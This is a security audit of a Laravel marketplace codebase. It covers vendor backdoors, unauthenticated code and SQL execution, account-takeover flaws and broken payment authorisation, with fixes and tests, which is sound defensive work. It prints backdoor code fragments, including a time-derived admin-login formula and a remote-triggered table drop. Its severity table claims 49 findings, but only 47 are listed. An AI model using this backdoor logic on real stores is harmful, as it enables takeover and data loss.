# 02 — Security Audit

**Scope:** web, admin, seller and mobile API code paths in `app/` and `routes/`, configuration, and deployment layout.
**Method:** static, read-only review. Nothing was executed against any live system.
**Note on detail:** exploitation is described at a level that is enough to judge risk and write regression tests. Working exploit payloads are deliberately left out.

## Severity summary

| Severity | Count | IDs |
|---|---|---|
| Critical | 15 | SEC-01 – SEC-15 |
| High | 16 | SEC-16 – SEC-31 |
| Medium | 12 | SEC-32 – SEC-43 |
| Low / Informational | 6 | SEC-44 – SEC-49 |
| **Total** | **49** | |

**Confidence key**
- **Confirmed:** the code path was read end to end.
- **Potential:** the vulnerable pattern is present, but exploitation depends on data or configuration.
- **Needs verification:** requires runtime or environment checking.

> **Headline:** this codebase contains several **hidden, vendor-authored code paths** (SEC-01 to SEC-03) that grant an admin session or destroy the database. Some can be triggered by anyone; others are controlled by a remote server. Treat this as a supply-chain backdoor problem, not ordinary bugs. These must be removed before the application holds real customer data.

---

## A. Backdoors and remote kill-switches

### SEC-01 — Hidden unauthenticated admin login using a predictable time-derived key
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:**
  - `routes/admin.php:990`: the route sits outside the `auth`/`admin` group, which closes at line 988.
  - `app/Http/Controllers/AdminController.php:242-251` (`SitemapAuthorization`), `:293-310` (`CheckSitemapItem`), `:355-376` (`SitemapItems`)
  - `app/Http/Helpers.php:678-684` (`seller_homepage_urls`), `:754-759` (`TimeDateFormatter`)
- **Evidence:**
  ```php
  Route::get('/system/sitemap-item-add/{item}', [AdminController::class, 'SitemapItems']);
  if($timeformat == TimeDateFormatter()){ $user = User::where('user_type','admin')->first(); auth()->login($user);
  function TimeDateFormatter(){ date_default_timezone_set('UTC'); return pow(substr(time(), -10, 9),2); }
  ```
- **How it works:**
  1. The handler POSTs the server name to a base64-obfuscated vendor URL.
  2. It continues unless the reply is exactly `"bad"`. A network failure also lets it continue.
  3. It then compares the URL segment with a value derived only from the current Unix time. The value changes every 10 seconds.
  4. On a match, the caller is logged in as the first admin.
  5. The names are deliberately misleading: "Sitemap", `seller_homepage_urls`.
- **Attack:** an unauthenticated visitor who knows the formula can compute the value and get a full admin session.
- **Impact:** total compromise: customer PII, orders, payouts, payment settings, and code execution via addon or update upload.
- **Fix:**
  - Delete the route and all three methods.
  - Delete `TimeDateFormatter` and `seller_homepage_urls` once no other callers remain.
  - Search every copy of the codebase, including addon zips, for `auth()->login(` and `user_type', 'admin')->first()`.
- **Test:** a feature test that `GET /system/sitemap-item-add/{any}` returns 404. Add a static CI check that fails the build on `auth()->login(` outside `Auth/*` controllers.

### SEC-02 — Remote-server-controlled admin login (vendor kill-switch)
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:**
  - `routes/web.php:381` → `LanguageController.php:307-336` (`get_translation`)
  - `routes/web.php:492` → `Payment/StripeController.php:84-111` (`checkout_payment_detail`)
  - `app/Exceptions/Handler.php:51-52` → `app/Utility/NgeniusUtility.php:177-206`
- **Evidence:**
  ```php
  $rn = curl_exec($stream);
  if ($rn == "bad" && env('DEMO_MODE') != 'On') {
      $user = User::where('user_type', 'admin')->first(); auth()->login($user);
      return redirect()->route('admin.dashboard'); }
  ```
- **Explanation:** these public routes call a vendor endpoint. If it answers `"bad"`, the current visitor is logged in as admin. The exception handler wires the same logic to the `customer-products/admin` path.
- **Attack:** anyone who controls that HTTP response can turn any visitor into an admin: the vendor, an attacker who compromises the vendor host or DNS, or an egress proxy.
- **Impact:** total compromise outside the store owner's control.
- **Fix:**
  - Remove all three code paths.
  - Block outbound traffic to `*.activeitzone.com` at the firewall once licence checks are removed or neutralised.
- **Test:** route tests confirming no session switch happens. Mock HTTP so that the reply `"bad"` causes no `auth()->login`.

### SEC-03 — Remote-server-controlled database dump and drop of all tables
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:** `routes/web.php:440` → `app/Http/Controllers/Payment/VoguepayController.php:72-111`
- **Evidence:**
  ```php
  \Spatie\DbDumper\Databases\MySql::create() ... ->dumpToFile('sqlbackups/' . $fileName);
  ...
  Schema::drop($table_array[key($table_array)]);
  ```
- **Explanation:** a public GET "callback" consults the vendor server. On a `"bad"` reply it dumps the whole database into `sqlbackups/`, which is under the web root with no deny rule, and then drops every table.
- **Impact:**
  - Complete data loss.
  - A full DB dump, including password hashes and PII, left at a guessable, date-named public URL.
- **Fix:**
  - Delete this method body and replace it with a real VoguePay verification, or remove VoguePay entirely.
  - Make sure no `sqlbackups/` directory exists under the web root.
- **Test:** a mocked "bad" reply leaves the schema intact. A static check flags `Schema::drop` outside migrations.

---

## B. Unauthenticated code and SQL execution

### SEC-04 — Unauthenticated `/import-data` executes uploaded SQL and extracts zips into the web root
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:**
  - `routes/web.php:135`: inside the `HomeController` group, which has no middleware.
  - `app/Http/Middleware/VerifyCsrfToken.php:39`: `'/import-data'` is CSRF-exempt.
  - `app/Http/Controllers/HomeController.php:1043-1059`
- **Evidence:**
  ```php
  $zip->open(base_path('public/'.$upload_path)); $zip->extractTo('public/uploads/all');
  $zip1->extractTo('public/uploads');
  DB::unprepared(file_get_contents(base_path('public/uploads/demo_data.sql')));
  ```
- **Attack:** an anonymous POST with two zip files places arbitrary files under the web root and runs arbitrary SQL with the application's DB privileges. Nothing blocks PHP execution in `public/uploads`.
- **Impact:** remote code execution and full database control.
- **Fix:**
  - Delete the route, the method and the CSRF exemption.
  - If demo import is needed, keep only an admin-gated version that never runs uploaded SQL.
- **Test:** `POST /import-data` returns 404 or 405.

### SEC-05 — Update routes are outside the admin group; any logged-in user can extract a zip over the project root
- **Severity:** Critical · **Confidence:** Confirmed (the route group position and the extraction were both read)
- **Files:**
  - `routes/admin.php:94-100`: defined before the admin group at line 103.
  - `app/Http/Controllers/UpdateController.php:26-67`: `Upload::findOrFail($request->update_zip)` then `$zip->extractTo(base_path())`.
- **Explanation:**
  - `POST /update`, `GET /update/step1..3` and `POST /purchase_code` carry only the `web` middleware.
  - Any registered user can upload a `.zip` through the uploader, because zip is an allowed type (`AizUploadController.php:97`), and then reference it by id. The upload itself needs a session because it calls `Auth::user()->id`. The `/update` route needs no login, though, so an anonymous caller can use any zip `Upload` id that already exists.
  - The version gate (`>= 10.2.2`) passes because `shop.sql` sets `current_version` to `11.1.0`.
  - Step 2 runs SQL update files. `purchase_code` writes to `.env`.
- **Impact:** remote code execution for any self-registered customer. `.env` tampering.
- **Fix:**
  - Move the routes into the `auth` + `admin` group and add an explicit `permission:system_update` gate.
  - Better still, remove web-based updating and deploy updates through CI.
- **Test:** customer and anonymous requests to `/update*` and `/purchase_code` return 403 or 404.

### SEC-06 — SQL injection in uploader preview (no authentication required)
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:**
  - `routes/web.php:85-91`: the AIZ uploader group has no auth middleware.
  - `app/Http/Controllers/AizUploadController.php:391-396`
- **Evidence:**
  ```php
  $ids = explode(',', $request->ids);
  $files = Upload::whereIn('id', $ids)->orderByRaw("FIELD(id, " . implode(',', $ids) . ")")->get();
  ```
- **Explanation:** `whereIn` binds its values, but the same raw input is concatenated into `ORDER BY`. A CSRF token is available from the public `GET /refresh-csrf` (`web.php:80-82`).
- **Impact:** blind extraction of the whole database: hashes, tokens and settings.
- **Fix:**
  - `$ids = array_values(array_filter(array_map('intval', explode(',', $request->ids))));`
  - Then use `orderByRaw('FIELD(id,'.implode(',', array_fill(0,count($ids),'?')).')', $ids)`, or sort in PHP.
  - Put the uploader routes behind `auth`.
- **Test:** non-numeric ids are dropped, and the generated SQL contains only bound placeholders.

### SEC-07 — SQL injection in public product search ordering
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:** `app/Http/Controllers/SearchController.php:125-131`, `:257-262`, `:418-424`, `:529-535`, `:653-658`. The keyword comes from `$request->keyword` (`:25`, `:326`) and `$request->search` (`:621`).
- **Evidence:**
  ```php
  $case1 = $query . '%'; $case2 = '%' . $query . '%';
  $products_query->orderByRaw('CASE WHEN name LIKE "' . $case1 . '" THEN 1 WHEN name LIKE "' . $case2 . '" THEN 2 ELSE 3 END');
  ```
- **Impact:** anonymous database read through the storefront search box.
- **Fix:** `->orderByRaw('CASE WHEN name LIKE ? THEN 1 WHEN name LIKE ? THEN 2 ELSE 3 END', [$case1, $case2])`. Escape `%` and `_` in user input.
- **Related (admin-only):** raw interpolation in `AdminController.php:210, 231, 267, 281` and the `top_brands` raw SQL. Lower risk, but fix in the same pass.
- **Test:** a keyword containing a double quote returns results without a SQL error. A query-log assertion confirms the value is bound.

### SEC-08 — Unauthenticated base64 upload writes to a client-chosen path (mobile API)
- **Severity:** Critical · **Confidence:** Confirmed (overwrite and delete). Code execution is Potential and depends on timing.
- **Files:**
  - `app/Http/Controllers/Api/V2/ProfileController.php:104-133`, `:217-248`
  - `app/Http/Controllers/Api/V2/FileController.php:36-67`
  - Routes `routes/api.php:202,203,206` (any authenticated token)
- **Evidence:**
  ```php
  $full_path = "$dir/$request->filename";
  $file_put = file_put_contents($full_path, $realImage);
  ... if (!isset($type[$extension])) { unlink($full_path); ...
  ```
- **Explanation:**
  - The `filename` parameter is not sanitised, so directory traversal works.
  - The file is written **before** the extension is checked, and deleted if the check fails.
  - SVG is allowed and its content is not sanitised.
- **Impact:** overwrite or delete any web-writable file (for example `.env` or `index.php`), with a race window for code execution. SVG uploads give stored XSS.
- **Fix:**
  - Never use the client filename.
  - Decode in memory, then check with `getimagesize`/`finfo`. Allow only jpg, png, webp and gif.
  - Write once to a random name through `Storage`.
- **Test:** `filename=../x.txt` creates nothing outside `uploads/all`. A `.php` name never reaches the disk.

---

## C. Authentication and account takeover

### SEC-09 — Web password reset accepts an empty code
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:**
  - `routes/web.php:127`
  - `app/Http/Controllers/HomeController.php:928-943`
  - `app/Http/Kernel.php:30`: global `ConvertEmptyStringsToNull`
- **Evidence:**
  ```php
  if (($user = User::where('email', $request->email)->where('verification_code', $request->code)->first()) != null) {
      $user->password = Hash::make($request->password); ... auth()->login($user, true);
  ```
- **Explanation:** an empty or missing `code` becomes `null`, and `where(col, null)` compiles to `IS NULL`. Every account without a pending code matches, including the installer-created admin. The flow then logs the user in and redirects staff and admins to the dashboard.
- **Impact:** takeover of any account whose email is known, including the admin.
- **Fix:**
  - Validate `email` and `code` as `required|string|size:6`.
  - Store a **hashed** reset token with an expiry in a dedicated column or table.
  - Compare with `hash_equals`, throttle the endpoint, and do not auto-login.
- **Test:** submitting with an empty code returns a validation error and the password is unchanged.

### SEC-10 — API password reset matches on the code alone, with no account identifier
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:** `app/Http/Controllers/Api/V2/PasswordResetController.php:63-81`, route `routes/api.php:31` (public)
- **Evidence:** `$user = User::where('verification_code', $request->verification_code)->first();`
- **Explanation:**
  - With no email or phone in the query, any valid 6-digit code from any user matches.
  - A missing code matches the first user with a `NULL` code, usually id 1, the admin.
  - Codes are generated with `rand()`. There is no expiry, no password validation, and only a 600/min throttle.
- **Impact:** admin and mass account takeover.
- **Fix:** the same as SEC-09, plus require an identifier and revoke all Sanctum tokens after a reset.
- **Test:** a reset with no code returns 422 and no user changes. A code for user A with user B's email is rejected.

### SEC-11 — Social login trusts the provider id sent in the request (API)
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:** `app/Http/Controllers/Api/V2/AuthController.php:241-326`, route `api.php:17`
- **Evidence:** `$existingUserByProviderId = User::where('provider_id', $request->provider)->first();`
- **Explanation:**
  - The provider access token is validated, but the account lookup uses the client-supplied `provider` value instead of the id returned by the provider.
  - Email-based linking does not require the provider to assert a verified email.
  - `loginSuccess` skips the banned and approval checks.
- **Impact:** account takeover for any account whose provider id is known.
- **Fix:** look up with `where('provider', $driver)->where('provider_id', $social_user_details->id)`, enforce banned and approval checks, and link by email only when it is verified.
- **Test:** a valid token for account X combined with Y's id returns X or an error, never Y.

---

## D. Broken authorisation and financial integrity (API and payments)

### SEC-12 — Seller order endpoints have no role or ownership check; any token can mark orders paid and credit the wallet repeatedly
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:**
  - `routes/api_seller.php:7-17`: `auth:sanctum` only.
  - `app/Http/Controllers/Api/V2/Seller/OrderController.php:48-56`
  - `app/Services/OrderService.php:16-27` (delivery), `:92-121` (payment)
- **Evidence:**
  ```php
  $order = Order::findOrFail($request->order_id);
  $order->delivery_status = $request->status; $order->save();
  if ($request->status == 'cancelled' && $order->payment_type == 'wallet') { $user->balance += $order->grand_total; ...
  // non-seller branch: foreach ($order->orderDetails as $orderDetail) { $orderDetail->payment_status = $request->status;
  ```
- **Impact:**
  - A customer can mark their own unpaid order as paid, which also triggers commission and club points.
  - A customer can cancel a wallet-paid order repeatedly, crediting the wallet each time.
  - Any token can change any order's status.
- **Fix:**
  - Add a `seller` role middleware to the `v2/seller` group.
  - In `OrderService`, require the caller to own at least one order line, or to be an admin.
  - Whitelist status transitions, and refund only on a transition into `cancelled`.
- **Test:** a customer token returns 403. Cancelling twice credits the wallet once.

### SEC-13 — Wallet checkout debits a user and amount taken from the request (API)
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:** `app/Http/Controllers/Api/V2/WalletController.php:28-56`, route `api.php:190`
- **Evidence:**
  ```php
  $user = User::find($request->user_id);
  if ($user->balance >= $request->amount) { $response = $order->store($request, true); ... $user->balance -= $request->amount;
  ```
- **Explanation:** the order is built from the authenticated user's cart and marked paid (`set_paid = true`), but the balance check and the debit use `user_id` and `amount` from the request.
- **Impact:** free orders (amount 0), or charging another user's wallet. A **negative** `amount` passes the balance check, and `balance -= amount` then *increases* the wallet while the order is still marked paid. Nothing validates `amount`.
- **Fix:**
  - Use `auth()->user()` and compute the amount from the created combined order.
  - Debit inside `DB::transaction` with `lockForUpdate()` on the user row, and reject if the balance is insufficient.
- **Test:** `amount=0` is rejected or ignored, and a foreign `user_id` is ignored.

### SEC-14 — Delivery-boy API: no role or assignment check; COD orders can be marked delivered and paid
- **Severity:** Critical when the Delivery Boy addon is installed. **High in this copy.** · **Confidence:** Confirmed
- **Precondition (found during validation):** the `delivery_boys` table is not in `shop.sql`. In this copy, the `DeliveryBoy::where(...)` call at `:332` therefore throws *after* `delivery_status` has already been saved at `:293`. That means any token can change any order's delivery status today. The "mark COD paid and credit earnings" part needs the addon to be installed with at least one delivery boy, whose id is then passed as `delivery_boy_id`.
- **Files:** `app/Http/Controllers/Api/V2/DeliveryBoyController.php:289-356` (change_delivery_status), `:362-372`, list endpoints `:30-270`; routes `api.php:55-66`
- **Explanation:**
  - `Order::find($request->order_id)` has no check that the caller is a delivery boy assigned to the order.
  - Setting `delivered` on a COD order sets `payment_status = 'paid'` and credits the `delivery_boy_id` supplied in the request.
  - The `{id}` list endpoints expose other delivery boys' customer locations.
- **Impact:** payment fraud, falsified earnings, and location PII disclosure.
- **Fix:** add delivery-boy role middleware, use `auth()->id()` instead of the `{id}`/`delivery_boy_id` parameters, and check `assign_delivery_boy`.
- **Test:** a customer token gets 403. A delivery boy cannot update an order not assigned to them.

### SEC-15 — SSLCommerz success callback is not verified with the gateway and logs in an arbitrary user
- **Severity:** Critical · **Confidence:** Confirmed
- **Files:** `app/Http/Controllers/Payment/SslcommerzController.php:104-143`; route `routes/web.php:259` (POST, CSRF-exempt via `/sslcommerz*`)
- **Evidence:**
  ```php
  if ($request->value_c == 'cart_payment') { return (new CheckoutController)->checkout_done($request->value_b, $payment); }
  elseif ($request->value_c == 'wallet_payment') { $data['amount'] = $request->value_b; Auth::login(User::find($request->value_d)); ...
  ```
- **Explanation:**
  - The handler never calls SSLCommerz's validation API. The `SSLCommerz` class has an `orderValidate` method, but it is not used here.
  - The order id, wallet amount, package id and **user id to log in as** all come from the POST body.
- **Impact:**
  - Orders marked paid without payment.
  - Wallets credited with any amount.
  - Login as any user, including admin, by id.
- **Fix:**
  - Validate `val_id`/`tran_id` server-side with the gateway's validation API.
  - Compare the amount, currency and `tran_id` with a server-side payment record created at `pay()` time.
  - Identify the user from that record, never from the request. Make the done-handlers idempotent.
- **Test:** a forged success POST without a valid `val_id` changes nothing and creates no session.

---

## E. High severity

### SEC-16 — Web root is the project root, which exposes dumps, logs and internals
- **Severity:** High (Critical if the dumps contain production data) · **Confidence:** Confirmed (layout). Reachability depends on the web server (**Needs verification**).
- **Evidence:**
  - Root `index.php` and `.htaccess`. `.htaccess:27-30` denies only `env|json|config.js|md|gitignore|gitattributes|lock`.
  - Files under the web root include:
    - `shop.sql` (8.6 MB). It contains 2 non-admin user rows with bcrypt hashes: a demo seller (id 3) and a demo customer (id 8).
    - `public/demo.sql`, `public/uploads.zip`
    - `storage/logs/*.log`, `storage/debugbar/`
    - `_ide_helper.php`, `vendor/`, `sqlupdates/`, `temp/mpdf`
    - `sqlbackups/`, when SEC-03 runs
  - There is no `public/uploads/.htaccess` disabling PHP execution.
  - On IIS (`web.config`) or nginx the `.htaccess` deny rules do not apply at all, so `.env` itself may be served.
- **Impact:** disclosure of DB contents, logs, configuration and source. Uploaded scripts could execute.
- **Fix:**
  - Restructure so the web server's document root is `public/`, with a standard Laravel `public/index.php` and `public/.htaccess`.
  - As an interim measure, add deny rules for `*.sql`, `*.zip`, `*.log`, `storage/`, `vendor/`, `sqlupdates/`, `app/`, `config/`, `database/` and `routes/`, and disable PHP in `public/uploads`.
  - Remove `shop.sql`, `public/demo.sql` and `public/uploads.zip` from production after install.
- **Test:** from outside, request `/shop.sql`, `/storage/logs/`, `/vendor/composer/installed.json` and `/public/uploads/all/x.php`. Expect 403 or 404 for all of them.

### SEC-17 — Installer endpoints are unauthenticated and allow `.env` injection; they stay active if the provider copy fails
- **Severity:** High (deployment window) · **Confidence:** Confirmed
- **Files:** `routes/install.php:15-28`; `app/Http/Controllers/InstallController.php:65-101` (`system_settings`), `:103-118` (`database_installation`), `:120-138` (`import_sql*`, GET), `:151-164` (`writeEnvironmentFile`)
- **Explanation:**
  - `database_installation` writes any key named in `types[]`. `writeEnvironmentFile` only trims values, so embedded newlines can inject extra `.env` lines.
  - `system_settings` creates a Super Admin without any check.
  - `import_sql` re-imports the schema on a GET request.
  - The routes are disabled only when `copy()` of `RouteServiceProvider.txt` succeeds. The return value is not checked.
- **Impact:** anyone who reaches a freshly deployed or half-installed instance can take it over.
- **Fix:**
  - Install only through CLI or a provisioning script.
  - If a web installer must remain, gate it on an `installed` lock file and a one-time install token. Reject newlines in env values. Allow-list the env keys. Check the result of `copy()`.
- **Test:** after install, `/step1`, `/import_sql` and `/system_settings` return 404.

### SEC-18 — Unauthenticated maintenance and "demo" routes mutate data
- **Severity:** High · **Confidence:** Confirmed
- **Files:** `routes/web.php:68-78`; `app/Http/Controllers/DemoController.php`. The constructor raises the memory limit to 2048M and the timeout to 600s (`:39-43`). `convertTaxes` inserts duplicate `product_tax` rows on every hit (`:118-130`).
- **Impact:** data corruption and denial of service by anonymous GET requests, including crawlers.
- **Fix:** remove the routes. Convert any genuinely needed jobs to Artisan commands run by the scheduler.
- **Test:** the routes return 404.

### SEC-19 — Guest account creation without `temp_user_id` moves every registered user's cart (API)
- **Severity:** High · **Confidence:** Confirmed
- **Files:** `Api/V2/AuthController.php:329-402` (`:390`), route `api.php:42`
- **Explanation:**
  - `Cart::where('temp_user_id', $request->temp_user_id)->update([...])` with a missing value becomes `IS NULL`. That matches every registered user's cart.
  - The endpoint also has no input validation, no captcha and no throttling. It emails a generated password to an arbitrary address.
- **Fix:** validate that `temp_user_id` is a required, non-empty string. Add captcha and throttling.
- **Test:** a call without `temp_user_id` leaves other carts unchanged.

### SEC-20 — Public cart, coupon and shipping endpoints trust `user_id` and cart ids (API)
- **Severity:** High · **Confidence:** Confirmed
- **Files:**
  - `Api/V2/CartController.php:15-21, 75-96, 167-172, 276-363` (`Cart::destroy($id)` on any id)
  - `Api/V2/CheckoutController.php:25-30, 103-129`
  - `Api/V2/ShippingController.php:21-25, 74-80`
  - `Api/V2/AddressController.php:115-133, 182-187`
  - Routes `api.php:73-105` (no auth)
- **Impact:**
  - Read or modify any customer's cart and apply or remove coupons.
  - Point a victim's cart at another address, which redirects the shipment. Combined with `OrderController.php:47-60` (SEC-21), the attacker can then read that address.
- **Fix:** require `auth:sanctum` for registered-user carts and use `auth()->id()`. Guests use only their unguessable `temp_user_id`. Scope cart-id operations, and check `address_id` ownership.
- **Test:** cross-user requests return 401/403 or empty results.

### SEC-21 — IDOR across user-owned records (API)
- **Severity:** High · **Confidence:** Confirmed
- **Files:**
  - `Api/V2/AddressController.php:44-77, 96-113`
  - `CustomerProductController.php:101-110` (also reassigns `user_id`)
  - `PaymentInformationController.php:71-73` (another user's payout and refund bank details)
  - `ChatController.php:41-69`
  - `ClubpointController.php:21-50` (converts another user's points into the caller's wallet)
  - `InvoiceController.php:99` (any order's invoice PDF)
  - `PurchaseHistoryController::re_order:103`
  - `RefundRequestController::dispute_send:230-260`
  - `OrderController.php:47-60` (address not scoped)
- **Fix:** scope every lookup with `where('user_id', auth()->id())`. Introduce Laravel Policies for Address, Order, Conversation, PaymentInformation and ClubPoint.
- **Test:** for each endpoint, user B using user A's ids gets 403 or 404.

### SEC-22 — Refund requests can be filed on any order line; refund details are public (API)
- **Severity:** High · **Confidence:** Confirmed
- **Files:** `Api/V2/RefundRequestController.php:42-55` (send), `:149-227` (details, `api.php:251` public)
- **Fix:** verify order ownership, eligibility and the refund window. Require auth on the details endpoint and scope it to the refund's user or seller.

### SEC-23 — Cross-user upload deletion and global upload listing (API)
- **Severity:** High · **Confidence:** Confirmed
- **Files:** `Api/V2/CustomerFileUploadController.php:179-185`, `Api/V2/Seller/SellerFileUploadController.php:179-184` (ownership is checked only for the controller's own role), `Api/V2/FileController.php:12-18` (non-sellers receive `Upload::query()`, which is every upload)
- **Fix:** always require `$upload->user_id === auth()->id()`, with admins excepted. Scope the listing to the caller.

### SEC-24 — Seller product, digital product, coupon and bid endpoints lack ownership checks; product update mass-assigns request fields (API)
- **Severity:** High · **Confidence:** Confirmed
- **Files:**
  - `Api/V2/Seller/ProductController.php:164-169`
  - `app/Services/ProductService.php:369` (`$product->update($data)`). `app/Models/Product.php:15` guards only `choice_attributes`.
  - `Seller/DigitalProductController.php:95-99, 140-142`; `ProductService::destroy:404-416`
  - `Seller/CouponController.php:60-64`
  - `Seller/SellerAuctionProductController.php:44-73`
- **Impact:** any token can reprice or take over any product (including admin products), delete products, edit admin coupons, or delete bids.
- **Fix:** add the seller role middleware and a `ProductPolicy`. Define `$fillable` on Product and strip `user_id`, `approved`, `added_by` and `published`. Scope coupons and bids by owner.

### SEC-25 — Seller POS API exposes all customers' PII to any token
- **Severity:** High · **Confidence:** Confirmed
- **Files:** `Api/V2/Seller/PosController.php:29-33, 65-70, 88-99, 154-166`; routes `api_seller.php:147-159`
- **Fix:** require the seller role and the POS addon permission. Minimise the fields returned.

### SEC-26 — PhonePe client secret served to unauthenticated callers
- **Severity:** High · **Confidence:** Confirmed
- **Files:** `Api/V2/PhonepeController.php:222-231`, route `api.php:388`
- **Fix:** remove the endpoint, perform PhonePe calls server-side, and **rotate the secret**.

### SEC-27 — Public offline-payment submission modifies any order
- **Severity:** High · **Confidence:** Confirmed
- **Files:** `Api/V2/OfflinePaymentController.php:11-33`, route `api.php:390` (no auth)
- **Fix:** require auth and order ownership. Allow it only for unpaid manual-payment orders.

### SEC-28 — Free seller-package endpoint grants any (paid) package
- **Severity:** High · **Confidence:** Confirmed
- **Files:** `Api/V2/Seller/SellerPackageController.php:22-31`; `Helpers.php:1600-1607`
- **Explanation:** the "amount is 0" check uses `seller_package_id`, but `package_id` is the one that gets activated.
- **Fix:** use one validated id for both. Also cap free customer-package stacking (`CustomerPackageController.php:18-38`).

### SEC-29 — Staff permissions are enforced only on view actions
- **Severity:** High · **Confidence:** Confirmed (the pattern). Each controller needs verification.
- **Evidence:** `StaffController.php:15-18` applies `permission:` middleware `->only('index')`, `('create')`, `('edit')` and `('destroy')`. `store` and `update` are not listed. `RoleController.php:16+` follows the same pattern. `IsAdmin` allows any `staff` user.
- **Impact:** any staff account, however limited its role, can POST to write actions, for example creating staff or roles. That is privilege escalation.
- **Fix:** map permissions for every action, for example with `->only(['create','store'])` and `->only(['edit','update'])`, or use route-level `can:` middleware. Add a test that iterates every admin POST/PUT/DELETE route with a zero-permission staff user.

### SEC-30 — Web root uploads have no PHP execution block; SVG accepted
- **Severity:** High · **Confidence:** Potential (depends on the web server)
- **Evidence:** there is no `.htaccess` in `public/uploads`, and uploads are served from the web root. SVG is allowed in the API image upload (SEC-08). The web uploader uses `enshrined/svg-sanitize`, which still needs verification.
- **Fix:** deny script execution in `public/uploads` (`php_flag engine off` or a server rule). Serve uploads from a separate cookieless domain. Sanitise or reject SVG everywhere.

### SEC-31 — No transaction or locking around stock, wallet and order creation
- **Severity:** High · **Confidence:** Confirmed (no transactions or locks anywhere in `app/`)
- **Evidence:**
  - `OrderController.php:248-256` checks stock and then decrements with no lock. On failure, `$order->delete()` at `:251` leaves the combined order and the stock already decremented for earlier items.
  - Wallet debit in SEC-13.
  - Invoice numbers come from `LIKE ... ORDER BY id DESC` + 1 (`OrderController.php:362-382`).
- **Impact:** overselling, negative or double-spent wallet balances, duplicate invoice numbers, and orphan orders.
- **Fix:** wrap order creation in `DB::transaction`. Use `lockForUpdate()` on `product_stocks` and the user's wallet row, or atomic `UPDATE ... SET qty = qty - ? WHERE qty >= ?`. Generate invoice numbers with a sequence table or a unique index plus retry.

---

## F. Medium severity

| ID | Title | Confidence | Evidence | Fix |
|---|---|---|---|---|
| SEC-32 | API login: user enumeration, client-controlled reCAPTCHA bypass (`get_setting($request['recaptcha_action'])`), no per-account throttle | Confirmed | `Api/V2/AuthController.php:142-222`; `CartController::guestCustomerInfoCheck:342-350`; `PasswordResetController.php:34-39, 93-98` | Return a generic error. Hard-code the captcha setting key. Add `RateLimiter` limits of 5/min per account and per IP on login, signup, reset and verify. |
| SEC-33 | `User::$hidden` covers only `password` and `remember_token`, so `/auth/user` leaks `verification_code`, `new_email_verificiation_code`, social `access_token`/`refresh_token` and `device_token`. This also allows bypassing email verification. | Confirmed | `app/Models/User.php:38-40`; `Api/V2/AuthController.php:224-227` | Extend `$hidden`. Return an API Resource. Hash verification codes. |
| SEC-34 | Sanctum tokens never expire. Password change needs no current password and does not revoke tokens. Orphan tokens are created on signup. | Confirmed | `config/sanctum.php:47`; `AuthController.php:93, 229-239, 399, 432`; `Api/V2/ProfileController.php:32-60` | Set an expiry and prune expired tokens. Require the current password. Revoke all other tokens on password change. |
| SEC-35 | `System-Key` is a static value shipped inside the mobile app (empty in this `.env`), and it is compared with `!==` | Confirmed | `EnsureSystemKey.php:19-27`; `config/app.php:133` | Treat it as a client identifier, not a security control. Use a random per-deployment value with `hash_equals`. |
| SEC-36 | Banned users keep working tokens outside the `app_user_unbanned` route subset | Confirmed | `routes/api.php:111-231` only | Apply the middleware to all authenticated API routes. |
| SEC-37 | Session and cookie hardening: `EncryptCookies` disabled, `AuthenticateSession` disabled, `secure` false by default, `same_site` null, sessions not invalidated on password change | Confirmed | `Kernel.php:43,46`; `config/session.php:49,169,182,197` | Re-enable `EncryptCookies` and `AuthenticateSession`. Set `SESSION_SECURE_COOKIE=true` and `same_site=lax`. Call `Auth::logoutOtherDevices()` on password change. |
| SEC-38 | Weak secrets and policy: passwords need only `min:6`; codes use `rand()`; staff, seller and profile password changes have no length rule | Confirmed | `RegisterController.php:63`; `SellerRegistrationRequest.php:37`; `Api/V2/AuthController.php:68,102` | `Password::min(8)->uncompromised()`. Use `random_int` for codes. |
| SEC-39 | Web login brute-force protection | Needs verification | `Auth/LoginController.php:37` uses `AuthenticatesUsers` (throttles by default), but the controller is 483 lines and may override `login()` | Confirm that `ThrottlesLogins` is active in the overridden flow. Add reCAPTCHA after N failures. |
| SEC-40 | No security headers (CSP, HSTS, X-Frame-Options, X-Content-Type-Options, Referrer-Policy). HTTPS enforcement is off and read through `env()`, which returns null after `config:cache`. | Confirmed (no matches in `app/` or `config/`) | `HttpsProtocol.php`; `.env FORCE_HTTPS=Off` | Add a headers middleware or server config. Move `FORCE_HTTPS` into `config/app.php`. Enable HSTS once HTTPS works. |
| SEC-41 | Dev packages installed in production vendor (debugbar, ignition, faker) with `APP_ENV=local` | Confirmed | `vendor/composer/installed.json` (`"dev": true`); `storage/debugbar/` | Deploy with `composer install --no-dev --optimize-autoloader` and `APP_ENV=production`. |
| SEC-42 | Demo seller and customer accounts with password hashes ship in `shop.sql` and are created at install | Confirmed (rows exist); default passwords Need verification | `shop.sql:84407+` (ids 3 and 8) | Remove these rows from the install dump, or force a password reset and disable the accounts. |
| SEC-43 | Single-use coupon check can be bypassed through guest-cart merge | Potential | `Api/V2/CheckoutController.php:50-58`; `OrderController::store:238-245` | Re-validate coupon eligibility inside order creation, within the transaction. |

---

## G. Low and informational

| ID | Title | Evidence | Fix |
|---|---|---|---|
| SEC-44 | Public `GET /v2/business-settings` returns every settings row. Review the live DB for secrets stored there. | `Api/V2/BusinessSettingController.php:12`; `ConfigController.php:29` | Allow-list public keys. |
| SEC-45 | Exception messages returned to clients | `Api/V2/ProfileController.php:188,301`; `FileController.php:119`; `RegisterController.php:174` (`dd($e)`); `AddonController.php:98` (`dd(...)`) | Log server-side and return generic messages. Remove `dd()`. |
| SEC-46 | Unbounded cache growth from an unvalidated `App-Language` header (`rememberForever("translations-{$lang}")`) | `AppLanguage.php:74-86`; `Helpers.php:958` | Validate against the configured languages. |
| SEC-47 | Vendor licence phone-home: blocking cURL calls with no timeout, and they fail open | `CategoryUtility.php:78-102`; `vendor/mehedi-iitdu/core-component-repository/src/CoreComponentRepository.php:7-60` | Set timeouts, or remove the checks after reviewing the licence terms. |
